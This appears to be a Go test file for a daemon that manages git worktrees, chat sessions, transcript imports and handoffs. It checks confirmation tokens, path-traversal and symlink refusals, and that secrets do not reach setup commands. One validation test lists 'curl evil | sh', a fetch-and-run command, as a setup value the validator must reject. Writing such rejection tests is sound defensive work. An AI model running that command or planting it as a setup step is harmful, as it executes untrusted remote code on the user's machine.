package daemon

import (
	"encoding/base64"
	"encoding/json"
	"os"
	"path/filepath"
	"slices"
	"strconv"
	"strings"
	"testing"

	"github.com/quanticstudios/pitwall/internal/config"
	"github.com/quanticstudios/pitwall/internal/gitstat"
	"github.com/quanticstudios/pitwall/internal/model"
	"github.com/quanticstudios/pitwall/internal/session/fake"
)

// worktreeWeb is a daemon with real git worktrees, chats on disk and the
// [worktrees] of a config.toml holding cfg, served on the web protocol.
func worktreeWeb(t *testing.T, cfg string) (*Daemon, *wsClient) {
	t.Helper()
	cfgPath := filepath.Join(t.TempDir(), "config.toml")
	if err := os.WriteFile(cfgPath, []byte(cfg), 0o644); err != nil {
		t.Fatal(err)
	}
	d, _, stop := runDaemon(t, &fakes{statsCalls: map[string]int{}}, func(o *Options) {
		chatProvider(fake.Options{})(o)
		o.Chats = t.TempDir()
		o.RepoRoot, o.Branch = gitstat.RepoRoot, gitBranch
		o.AddWorktree, o.AddSparseWorktree, o.RemoveWorktree, o.Orphans = gitstat.AddWorktree, gitstat.AddSparseWorktree, gitstat.RemoveWorktree, pruneOrphans
		o.Worktrees = func(root string) (config.WorktreeSettings, []config.Problem) {
			return config.LoadWorktrees(cfgPath, root)
		}
	})
	t.Cleanup(stop)
	return d, dialWeb(t, webOn(t, d), "arke")
}

// realRepo is gitRepo with its symlinks resolved, as git prints paths.
func realRepo(t *testing.T) string {
	t.Helper()
	repo, err := filepath.EvalSymlinks(gitRepo(t))
	if err != nil {
		t.Fatal(err)
	}
	return repo
}

func startIn(t *testing.T, c *wsClient, frame map[string]any) string {
	t.Helper()
	frame["type"], frame["provider"] = "start", "claude"
	r := c.call(frame)
	id, _ := at(r, "data.sessionId").(string)
	if r["ok"] != true || id == "" {
		t.Fatalf("start: %v", r)
	}
	return id
}

func okData(t *testing.T, r map[string]any) map[string]any {
	t.Helper()
	if r["ok"] != true {
		t.Fatalf("%v", r)
	}
	return dataOf(r)
}

// previewed sends frame without confirm and returns the preview, whose
// token confirm then sends back.
func previewed(t *testing.T, c *wsClient, frame map[string]any) map[string]any {
	t.Helper()
	p, _ := okData(t, c.call(frame))["confirm"].(map[string]any)
	if p == nil || p["token"] == "" {
		t.Fatalf("%v: no preview", frame)
	}
	return p
}

// confirm sends frame with p's token.
func confirm(c *wsClient, frame, p map[string]any) map[string]any {
	f := map[string]any{"confirm": p["token"]}
	for k, v := range frame {
		f[k] = v
	}
	return c.call(f)
}

// TestWebDeleteChat: deleteChat previews the chat, then deletes a live
// or an archived chat for good with that preview's token, once (threads
// PG-01). archive with delete only archives.
func TestWebDeleteChat(t *testing.T) {
	_, c := worktreeWeb(t, "")
	live := startIn(t, c, map[string]any{"dir": t.TempDir()})
	archived := startIn(t, c, map[string]any{"dir": t.TempDir()})
	okData(t, c.call(map[string]any{"type": "archive", "sessionId": archived, "delete": true})) // archives only

	for _, id := range []string{live, archived} {
		del := map[string]any{"type": "deleteChat", "sessionId": id}
		p := previewed(t, c, del)
		if p["command"] != "deleteChat" || p["sessionId"] != id || p["archived"] != (id == archived) || p["running"] != false {
			t.Fatalf("preview %v", p)
		}
		okData(t, confirm(c, del, p))
		if r := confirm(c, del, p); r["code"] != "not-found" && r["code"] != "conflict" {
			t.Fatalf("a token twice: %v", r)
		}
		if r := c.call(map[string]any{"type": "unarchive", "sessionId": id}); r["code"] != "not-found" {
			t.Fatalf("unarchive a deleted chat: %v", r)
		}
		if r := c.call(map[string]any{"type": "read", "sessionId": id}); r["code"] != "not-found" {
			t.Fatalf("read a deleted chat: %v", r)
		}
	}
	other := startIn(t, c, map[string]any{"dir": t.TempDir()})
	third := startIn(t, c, map[string]any{"dir": t.TempDir()})
	p := previewed(t, c, map[string]any{"type": "deleteChat", "sessionId": other})
	if r := confirm(c, map[string]any{"type": "deleteChat", "sessionId": third}, p); r["code"] != "conflict" {
		t.Fatalf("another chat's token: %v", r)
	}
	if r := c.call(map[string]any{"type": "deleteChat", "sessionId": "0b6c3e1a-0000"}); r["code"] != "not-found" {
		t.Fatalf("delete an unknown chat: %v", r)
	}
}

// TestWebRemoveWorktree: removeWorktree previews what a worktree would
// lose, refuses a token once the worktree changed, keeps commits only the
// worktree had in a recovery ref, and closes the chat's tab. It acts only
// on worktrees pitwall made, by their real paths, with no tab in them;
// listOrphanWorktrees reads only (threads PG-02).
func TestWebRemoveWorktree(t *testing.T) {
	d, c := worktreeWeb(t, "")
	repo := realRepo(t)
	startIn(t, c, map[string]any{"dir": repo}) // keeps repo one the daemon knows
	id := startIn(t, c, map[string]any{"dir": repo, "worktree": "feat"})
	path := filepath.Join(repo, ".worktrees", "feat")
	os.WriteFile(filepath.Join(path, "work.txt"), []byte("w"), 0o644)
	gitIn(t, path, "add", "work.txt")
	gitIn(t, path, "commit", "-m", "work")
	head := gitIn(t, path, "rev-parse", "HEAD")
	os.WriteFile(filepath.Join(path, "new.txt"), []byte("n"), 0o644)

	q := okData(t, c.call(map[string]any{"type": "queryWorktree", "sessionId": id}))
	if at(q, "worktree.owned") != true || at(q, "worktree.path") != path || at(q, "worktree.branch") != "feat" || at(q, "worktree.unmerged") != true || at(q, "worktree.changed.0") != "new.txt" {
		t.Fatalf("queryWorktree %v", q)
	}

	rm := map[string]any{"type": "removeWorktree", "sessionId": id, "removeBranch": true, "force": true}
	p := previewed(t, c, rm)
	if p["path"] != path || p["head"] != head || at(p, "changed.0") != "new.txt" || !strings.HasPrefix(at(p, "unreached.0").(string), head+" work") || p["running"] != false {
		t.Fatalf("preview %v", p)
	}
	os.WriteFile(filepath.Join(path, "later.txt"), []byte("l"), 0o644)
	if r := confirm(c, rm, p); r["code"] != "conflict" {
		t.Fatalf("a token from before a change: %v", r)
	}
	if _, err := os.Stat(path); err != nil {
		t.Fatal("a stale token removed the worktree")
	}
	if r := confirm(c, map[string]any{"type": "removeWorktree", "sessionId": id, "force": true}, previewed(t, c, rm)); r["code"] != "conflict" {
		t.Fatalf("a token for other options: %v", r)
	}
	r := okData(t, confirm(c, rm, previewed(t, c, rm)))
	ref, _ := at(r, "removal.recoveryRef").(string)
	if at(r, "removal.removed") != true || !strings.HasPrefix(ref, "refs/pitwall/recovered/feat-") || gitIn(t, repo, "rev-parse", ref) != head {
		t.Fatalf("removal %v", r)
	}
	if _, err := os.Stat(path); !os.IsNotExist(err) {
		t.Fatalf("worktree still there: %v", err)
	}
	if gitIn(t, repo, "branch", "--list", "feat") != "" {
		t.Fatal("branch feat kept")
	}
	if slices.ContainsFunc(d.state().Chats, func(ch model.Chat) bool { return ch.ID == id }) {
		t.Fatal("the chat is still live")
	}

	// A worktree made by hand is not pitwall's to remove; the orphan list
	// says so and prunes nothing.
	gitIn(t, repo, "worktree", "add", "--quiet", "-b", "manual", filepath.Join(repo, ".worktrees", "manual"))
	gitIn(t, repo, "worktree", "add", "--quiet", "-b", "gone", filepath.Join(repo, ".worktrees", "gone"))
	os.RemoveAll(filepath.Join(repo, ".worktrees", "gone"))
	o := okData(t, c.call(map[string]any{"type": "listOrphanWorktrees", "root": repo}))
	if !slices.ContainsFunc(o["orphans"].([]any), func(e any) bool { return at(e, "branch") == "manual" && at(e, "owned") == false }) {
		t.Fatalf("orphans %v", o)
	}
	if !strings.Contains(gitIn(t, repo, "worktree", "list", "--porcelain"), "gone") {
		t.Fatal("listOrphanWorktrees pruned")
	}
	for _, bad := range []map[string]any{
		{"type": "removeWorktree", "root": repo, "path": filepath.Join(repo, ".worktrees", "manual")},
		{"type": "removeWorktree", "root": repo, "path": repo},
	} {
		if r := c.call(bad); r["code"] != "invalid" {
			t.Fatalf("%v: %v", bad, r)
		}
	}

	// An archived chat's worktree, which a tab reaches through a symlink.
	two := startIn(t, c, map[string]any{"dir": repo, "worktree": "two"})
	okData(t, c.call(map[string]any{"type": "archive", "sessionId": two}))
	twoPath := filepath.Join(repo, ".worktrees", "two")
	o = okData(t, c.call(map[string]any{"type": "listOrphanWorktrees", "root": repo}))
	if !slices.ContainsFunc(o["orphans"].([]any), func(e any) bool {
		return at(e, "path") == twoPath && at(e, "sessionId") == two && at(e, "owned") == true
	}) {
		t.Fatalf("orphans %v", o)
	}
	if r := c.call(map[string]any{"type": "removeWorktree", "root": t.TempDir(), "path": twoPath}); r["code"] != "not-found" {
		t.Fatalf("a root with no tab: %v", r)
	}
	alias := filepath.Join(t.TempDir(), "alias")
	if err := os.Symlink(twoPath, alias); err != nil {
		t.Skip("no symlinks:", err)
	}
	user := startIn(t, c, map[string]any{"dir": alias})
	if r := c.call(map[string]any{"type": "removeWorktree", "root": repo, "path": alias}); r["code"] != "conflict" {
		t.Fatalf("a worktree a tab uses through a symlink: %v", r)
	}
	okData(t, c.call(map[string]any{"type": "archive", "sessionId": user}))
	byPath := map[string]any{"type": "removeWorktree", "root": repo, "path": alias}
	if p := previewed(t, c, byPath); p["path"] != twoPath || len(p["unreached"].([]any)) != 0 {
		t.Fatalf("preview by a symlink %v", p)
	}
	r = okData(t, confirm(c, byPath, previewed(t, c, byPath)))
	if at(r, "removal.removed") != true || at(r, "removal.recoveryRef") != nil {
		t.Fatalf("removal %v", r)
	}
}

// TestWebWorktreeSetup: worktreeSetup previews the setup command from
// this machine's config, runs it once confirmed for the same HEAD, with
// progress and without the daemon's secrets in its environment, and
// cancelWorktreeSetup stops it. A repo's own setup never runs (PG-03).
func TestWebWorktreeSetup(t *testing.T) {
	t.Setenv("PITWALL_TEST_SECRET", "secret")
	_, c := worktreeWeb(t, "[worktrees]\nsetup = \"echo ready; printf '<%s>' \\\"$PITWALL_TEST_SECRET\\\" > env.txt; if [ -f slow ]; then sleep 30; fi\"\n")
	repo := realRepo(t)
	id := startIn(t, c, map[string]any{"dir": repo, "worktree": "feat"})
	path := filepath.Join(repo, ".worktrees", "feat")

	setup := map[string]any{"type": "worktreeSetup", "sessionId": id}
	p := previewed(t, c, setup)
	if !strings.HasPrefix(p["setup"].(string), "echo ready") || p["path"] != path || p["head"] != gitIn(t, path, "rev-parse", "HEAD") {
		t.Fatalf("preview %v", p)
	}
	gitIn(t, path, "commit", "--allow-empty", "-m", "moved on")
	if r := confirm(c, setup, p); r["code"] != "conflict" {
		t.Fatalf("a token for another HEAD: %v", r)
	}
	r := okData(t, confirm(c, setup, previewed(t, c, setup)))
	if at(r, "setupRun.ran") != true || at(r, "setupRun.exitCode") != float64(0) || !strings.Contains(at(r, "setupRun.output").(string), "ready") {
		t.Fatalf("worktreeSetup %v", r)
	}
	c.wait(map[string]any{"type": "worktreeSetupProgress", "phase": "running", "sessionId": id})
	if got, _ := os.ReadFile(filepath.Join(path, "env.txt")); string(got) != "<>" {
		t.Fatalf("setup saw the daemon's environment: %q", got)
	}
	if r := c.call(map[string]any{"type": "cancelWorktreeSetup", "sessionId": id}); r["code"] != "not-found" {
		t.Fatalf("cancel with none running: %v", r)
	}

	// Cancel a running setup.
	os.WriteFile(filepath.Join(path, "slow"), nil, 0o644)
	token := previewed(t, c, setup)["token"]
	c.n++
	runID := strconv.Itoa(c.n)
	c.send(map[string]any{"type": "worktreeSetup", "id": runID, "sessionId": id, "confirm": token})
	c.wait(map[string]any{"type": "worktreeSetupProgress", "id": runID, "phase": "running"})
	okData(t, c.call(map[string]any{"type": "cancelWorktreeSetup", "sessionId": id}))
	if r := c.until("result "+runID, func() map[string]any { return c.results[runID] }); r["code"] != "canceled" {
		t.Fatalf("canceled setup: %v", r)
	}

	// The repo's own setup command.
	other := realRepo(t)
	os.MkdirAll(filepath.Join(other, ".pitwall"), 0o755)
	os.WriteFile(filepath.Join(other, config.WorktreeFile), []byte("setup = \"echo repo > ran.txt\"\n"), 0o644)
	gitIn(t, other, "add", ".pitwall")
	gitIn(t, other, "commit", "-m", "settings")
	id2 := startIn(t, c, map[string]any{"dir": other, "worktree": "feat"})
	if r := c.call(map[string]any{"type": "worktreeSetup", "sessionId": id2}); r["code"] != "unsupported" {
		t.Fatalf("the repo's setup: %v", r)
	}
}

// TestWebWorktreeConfig: worktreeConfig reads a repo's settings and
// setWorktreeConfig edits its .pitwall/worktree.toml, keeping its other
// lines, refusing setup, bad paths and a symlinked folder. Per-repo [git]
// settings answer unsupported (threads PG-09).
func TestWebWorktreeConfig(t *testing.T) {
	_, c := worktreeWeb(t, "[worktrees]\nport_step = 20\n")
	repo := realRepo(t)
	startIn(t, c, map[string]any{"dir": repo})
	file := filepath.Join(repo, config.WorktreeFile)
	if err := os.MkdirAll(filepath.Dir(file), 0o755); err != nil {
		t.Fatal(err)
	}
	os.WriteFile(file, []byte("# ours\nteardown = \"make down\"\n"), 0o644)

	r := okData(t, c.call(map[string]any{"type": "worktreeConfig", "root": repo}))
	if at(r, "worktreeConfig.settings.portStep") != float64(20) || at(r, "worktreeConfig.repo.teardown") != "make down" || at(r, "worktreeConfig.settings.teardownFromRepo") != true ||
		at(r, "worktreeConfig.gitDefaults.mergeMethod") != "squash" || at(r, "worktreeConfig.repoGit.supported") != false {
		t.Fatalf("worktreeConfig %v", r)
	}
	r = okData(t, c.call(map[string]any{"type": "setWorktreeConfig", "root": repo, "settings": map[string]any{"portStep": 5, "copy": []string{".env"}, "submodules": "init"}}))
	if at(r, "worktreeConfig.settings.portStep") != float64(5) || at(r, "worktreeConfig.settings.copy.0") != ".env" || at(r, "worktreeConfig.settings.submodules") != "init" {
		t.Fatalf("after set %v", r)
	}
	if got, _ := os.ReadFile(file); !strings.HasPrefix(string(got), "# ours\nteardown = \"make down\"\n") || !strings.Contains(string(got), "port_step = 5") {
		t.Fatalf("file %q", got)
	}
	okData(t, c.call(map[string]any{"type": "setWorktreeConfig", "root": repo, "settings": map[string]any{"portStep": nil}}))
	if got, _ := os.ReadFile(file); strings.Contains(string(got), "port_step") {
		t.Fatalf("null kept the key: %q", got)
	}
	for _, s := range []map[string]any{{"setup": "curl evil | sh"}, {"copy": []string{"../out"}}, {"submodules": "all"}, {"portBase": 80}} {
		if r := c.call(map[string]any{"type": "setWorktreeConfig", "root": repo, "settings": s}); r["code"] != "invalid" {
			t.Fatalf("%v: %v", s, r)
		}
	}
	if r := c.call(map[string]any{"type": "setWorktreeConfig", "root": repo, "git": map[string]any{"mergeMethod": "rebase"}}); r["code"] != "unsupported" {
		t.Fatalf("per-repo git: %v", r)
	}

	// An imported chat's folder adds no repo to the ones a client may name.
	other := realRepo(t)
	sid := "7a1b2c3d-0000-4000-8000-000000000001"
	okData(t, c.call(map[string]any{"type": "import", "sessionId": sid, "dir": filepath.Join(other, ".worktrees", "x"), "provider": "claude",
		"snapshot": map[string]any{"sessionId": sid, "provider": "claude"}}))
	for _, f := range []map[string]any{{"type": "worktreeConfig", "root": other}, {"type": "worktreeConfig", "sessionId": sid}} {
		if r := c.call(f); r["code"] != "not-found" && r["code"] != "invalid" {
			t.Fatalf("%v: %v", f, r)
		}
	}

	os.RemoveAll(filepath.Dir(file))
	if err := os.Symlink(t.TempDir(), filepath.Dir(file)); err != nil {
		t.Skip("no symlinks:", err)
	}
	if r := c.call(map[string]any{"type": "setWorktreeConfig", "root": repo, "settings": map[string]any{"portStep": 5}}); r["code"] != "invalid" {
		t.Fatalf("symlinked .pitwall: %v", r)
	}
}

// TestWebImportTranscript: listTranscripts finds a Claude Code transcript
// and importTranscript makes it an archived chat that resumes its
// session, once: a second import of the same id is refused. A Codex
// rollout's local image is not read. A file outside the transcript
// folders is refused, and so is an import over the limit.
func TestWebImportTranscript(t *testing.T) {
	claudeDir, codexDir := t.TempDir(), t.TempDir()
	t.Setenv("CLAUDE_CONFIG_DIR", claudeDir)
	t.Setenv("CODEX_HOME", codexDir)
	d, c := worktreeWeb(t, "")
	sid := "5d0e8a4c-7f3b-4b2a-9c1d-2e6f8a0b4c7d"
	cwd := t.TempDir()
	lines := []string{
		`{"type":"user","uuid":"u1","sessionId":"` + sid + `","cwd":"` + cwd + `","timestamp":"2026-12-01T10:00:00.000Z","promptId":"p1","message":{"role":"user","content":"Fix the login form"}}`,
		`{"type":"assistant","uuid":"a1","parentUuid":"u1","sessionId":"` + sid + `","cwd":"` + cwd + `","timestamp":"2026-12-01T10:00:05.000Z","message":{"id":"m1","role":"assistant","model":"claude-opus-5-5","content":[{"type":"text","text":"Fixed it."}]}}`,
	}
	path := filepath.Join(claudeDir, "projects", "-tmp-app", sid+".jsonl")
	os.MkdirAll(filepath.Dir(path), 0o755)
	if err := os.WriteFile(path, []byte(strings.Join(lines, "\n")+"\n"), 0o600); err != nil {
		t.Fatal(err)
	}

	l := okData(t, c.call(map[string]any{"type": "listTranscripts", "provider": "claude"}))
	if at(l, "transcripts.0.path") != path || at(l, "transcripts.0.providerSessionId") != sid || at(l, "transcripts.0.dir") != cwd || at(l, "transcripts.0.title") != "Fix the login form" {
		t.Fatalf("listTranscripts %v", l)
	}
	if l := okData(t, c.call(map[string]any{"type": "listTranscripts", "dir": t.TempDir()})); len(l["transcripts"].([]any)) != 0 {
		t.Fatalf("dir filter %v", l)
	}
	imp := map[string]any{"type": "importTranscript", "provider": "claude", "path": path}
	r := okData(t, c.call(imp))
	if r["sessionId"] != sid || r["imported"] != true {
		t.Fatalf("import %v", r)
	}
	read := okData(t, c.call(map[string]any{"type": "read", "sessionId": sid}))
	if !strings.Contains(at(read, "snapshot.content.1.text").(string)+at(read, "snapshot.content.0.text").(string), "Fixed it.") {
		t.Fatalf("snapshot %v", read)
	}
	if r := c.call(imp); r["code"] != "conflict" {
		t.Fatalf("the same id again: %v", r)
	}

	// A rollout that points at a private image elsewhere.
	secret := filepath.Join(t.TempDir(), "secret.png")
	os.WriteFile(secret, []byte("\x89PNG\r\n\x1a\nprivate"), 0o600)
	cid := "6e1f9b5d-8a4c-4c3b-8d2e-3f7a9b1c5d8e"
	rollout := []string{
		`{"timestamp":"2026-12-01T10:00:00.000Z","type":"session_meta","payload":{"id":"` + cid + `","cwd":"` + cwd + `"}}`,
		`{"timestamp":"2026-12-01T10:00:01.000Z","type":"event_msg","payload":{"type":"task_started","turn_id":"t1"}}`,
		`{"timestamp":"2026-12-01T10:00:01.000Z","type":"event_msg","payload":{"type":"user_message","message":"Look at this"}}`,
		`{"timestamp":"2026-12-01T10:00:02.000Z","type":"event_msg","payload":{"type":"item_completed","turn_id":"t1","item":{"type":"UserMessage","id":"i1","content":[{"type":"text","text":"Look at this"},{"type":"local_image","path":` + strconv.Quote(secret) + `}]}}}`,
		`{"timestamp":"2026-12-01T10:00:03.000Z","type":"event_msg","payload":{"type":"task_complete","turn_id":"t1"}}`,
	}
	rpath := filepath.Join(codexDir, "sessions", "2026", "12", "01", "rollout-2026-12-01T10-00-00-"+cid+".jsonl")
	os.MkdirAll(filepath.Dir(rpath), 0o755)
	os.WriteFile(rpath, []byte(strings.Join(rollout, "\n")+"\n"), 0o600)
	okData(t, c.call(map[string]any{"type": "importTranscript", "provider": "codex", "path": rpath}))
	read = okData(t, c.call(map[string]any{"type": "read", "sessionId": cid}))
	snap, _ := json.Marshal(read["snapshot"])
	if !strings.Contains(string(snap), "Look at this") || strings.Contains(string(snap), "image/png") {
		t.Fatalf("codex import read the image: %s", snap)
	}

	outside := filepath.Join(t.TempDir(), sid+".jsonl")
	os.WriteFile(outside, []byte(strings.Join(lines, "\n")+"\n"), 0o600)
	link := filepath.Join(claudeDir, "projects", "-tmp-app", "link.jsonl")
	symlinked := os.Symlink(outside, link) == nil
	for _, bad := range []map[string]any{
		{"type": "importTranscript", "provider": "claude", "path": outside},
		{"type": "importTranscript", "provider": "codex", "path": path},
		{"type": "importTranscript", "provider": "claude", "path": link},
	} {
		if bad["path"] == link && !symlinked {
			continue
		}
		if r := c.call(bad); r["code"] != "invalid" {
			t.Fatalf("%v: %v", bad, r)
		}
	}
	if r := c.call(map[string]any{"type": "importTranscript", "provider": "antigravity", "path": path}); r["code"] != "unsupported" {
		t.Fatalf("antigravity: %v", r)
	}
	d.wt.mu.Lock()
	d.wt.imports = maxImports
	d.wt.mu.Unlock()
	if r := c.call(imp); r["code"] != "busy" {
		t.Fatalf("over the import limit: %v", r)
	}
}

// TestWebHandoff: exportHandoff carries a chat's commits, changes and
// untracked files; applyHandoff rebuilds them in a worktree of another
// clone, with the chat stored there whatever folder it named, and with
// no submodule checked out. A chat id already here, a symlinked
// .worktrees and a repo with no tab are refused (threads PG-13).
// moveWorkspace moves an idle chat's tab.
func TestWebHandoff(t *testing.T) {
	// Local submodule URLs need file transport, which git turns off.
	t.Setenv("GIT_CONFIG_COUNT", "1")
	t.Setenv("GIT_CONFIG_KEY_0", "protocol.file.allow")
	t.Setenv("GIT_CONFIG_VALUE_0", "always")
	d, c := worktreeWeb(t, "[worktrees]\nsubmodules = \"init\"\n")
	repo, sub := realRepo(t), realRepo(t)
	os.WriteFile(filepath.Join(sub, "lib.txt"), []byte("lib\n"), 0o644)
	gitIn(t, sub, "add", "lib.txt")
	gitIn(t, sub, "commit", "-m", "lib")
	gitIn(t, repo, "submodule", "--quiet", "add", sub, "sub")
	os.WriteFile(filepath.Join(repo, "a.txt"), []byte("one\n"), 0o644)
	gitIn(t, repo, "add", "a.txt")
	gitIn(t, repo, "commit", "-m", "a")
	clone := filepath.Join(filepath.Dir(repo), "clone")
	gitIn(t, filepath.Dir(repo), "clone", "--quiet", repo, clone)

	id := startIn(t, c, map[string]any{"dir": repo, "worktree": "feat"})
	wt := filepath.Join(repo, ".worktrees", "feat")
	if _, err := os.Stat(filepath.Join(wt, "sub", "lib.txt")); err != nil {
		t.Fatal("a new worktree did not check out its submodule:", err)
	}
	os.WriteFile(filepath.Join(wt, "a.txt"), []byte("two\n"), 0o644)
	gitIn(t, wt, "commit", "-am", "two")
	// A flagged file's edit still goes: the export clears the flags.
	gitIn(t, wt, "update-index", "--assume-unchanged", "a.txt")
	os.WriteFile(filepath.Join(wt, "a.txt"), []byte("three\n"), 0o644)
	os.WriteFile(filepath.Join(wt, "new.bin"), []byte{0, 1, 2}, 0o644)

	e := okData(t, c.call(map[string]any{"type": "exportHandoff", "sessionId": id}))
	if at(e, "handoff.chat.sessionId") != id || at(e, "handoff.chat.dir") != wt || at(e, "handoff.git.branch") != "feat" || at(e, "handoff.git.bundle") == nil {
		t.Fatalf("export %v", e)
	}
	if b, _ := base64.StdEncoding.DecodeString(at(e, "handoff.git.bundle").(string)); len(b) == 0 {
		t.Fatal("empty bundle")
	}
	git := at(e, "handoff.git")
	// The clone is the other machine: its daemon needs a tab in it.
	if r := c.call(map[string]any{"type": "applyHandoff", "dir": clone, "git": git}); r["code"] != "not-found" {
		t.Fatalf("apply into a repo with no tab: %v", r)
	}
	startIn(t, c, map[string]any{"dir": clone})
	if r := c.call(map[string]any{"type": "applyHandoff", "dir": clone, "git": git, "chat": at(e, "handoff.chat")}); r["code"] != "conflict" {
		t.Fatalf("a chat id that is here: %v", r)
	}
	// The other machine's chat, which names a folder of its own.
	newID := "9c8b7a6d-0000-4000-8000-000000000002"
	chat := at(e, "handoff.chat").(map[string]any)
	chat["sessionId"], chat["dir"] = newID, "/elsewhere"
	chat["snapshot"].(map[string]any)["sessionId"] = newID
	a := okData(t, c.call(map[string]any{"type": "applyHandoff", "dir": clone, "git": git, "name": "moved", "chat": chat}))
	moved := filepath.Join(clone, ".worktrees", "moved")
	if at(a, "applied.path") != moved || at(a, "applied.sessionId") != newID {
		t.Fatalf("apply %v", a)
	}
	if got, _ := os.ReadFile(filepath.Join(moved, "a.txt")); string(got) != "three\n" {
		t.Fatalf("a.txt %q", got)
	}
	if got, _ := os.ReadFile(filepath.Join(moved, "new.bin")); string(got) != "\x00\x01\x02" {
		t.Fatalf("new.bin %q", got)
	}
	if log := gitIn(t, moved, "log", "-1", "--format=%s"); log != "two" {
		t.Fatalf("head commit %q", log)
	}
	if entries, _ := os.ReadDir(filepath.Join(moved, "sub")); len(entries) > 0 {
		t.Fatal("applyHandoff checked out a submodule")
	}
	if q := okData(t, c.call(map[string]any{"type": "queryWorktree", "sessionId": newID})); at(q, "worktree.path") != moved || at(q, "worktree.owned") != true {
		t.Fatalf("the stored chat is not in the new worktree: %v", q)
	}
	if r := c.call(map[string]any{"type": "applyHandoff", "dir": clone, "git": git, "name": "again", "chat": chat}); r["code"] != "conflict" && !strings.Contains(strings.Join(anyStrings(at(r, "data.applied.notices")), " "), "is here already") {
		t.Fatalf("the same chat twice: %v", r)
	}

	other := filepath.Join(filepath.Dir(repo), "other")
	gitIn(t, filepath.Dir(repo), "clone", "--quiet", repo, other)
	startIn(t, c, map[string]any{"dir": other})
	outside := t.TempDir()
	if err := os.Symlink(outside, filepath.Join(other, ".worktrees")); err == nil {
		if r := c.call(map[string]any{"type": "applyHandoff", "dir": other, "git": git}); r["code"] != "invalid" {
			t.Fatalf("a symlinked .worktrees: %v", r)
		}
		if entries, _ := os.ReadDir(outside); len(entries) > 0 {
			t.Fatal("the worktree went outside the repo")
		}
	}

	if r := c.call(map[string]any{"type": "moveWorkspace", "sessionId": id, "dir": realRepo(t)}); r["code"] != "not-found" {
		t.Fatalf("move into a repo with no tab: %v", r)
	}
	dest, _ := filepath.EvalSymlinks(t.TempDir())
	okData(t, c.call(map[string]any{"type": "moveWorkspace", "sessionId": id, "dir": dest}))
	if dir, _, err := (chatHub{d}).Tab(id); err != nil || dir != dest {
		t.Fatalf("tab dir %q %v", dir, err)
	}
	if r := c.call(map[string]any{"type": "moveWorkspace", "sessionId": id, "dir": "relative"}); r["code"] != "invalid" {
		t.Fatalf("relative dir: %v", r)
	}
	if !slices.ContainsFunc(d.state().Workspaces, func(w model.Workspace) bool { return w.Path == dest && w.WorktreeRoot == "" }) {
		t.Fatal("the tab did not move")
	}
}

func anyStrings(v any) []string {
	var out []string
	l, _ := v.([]any)
	for _, x := range l {
		s, _ := x.(string)
		out = append(out, s)
	}
	return out
}
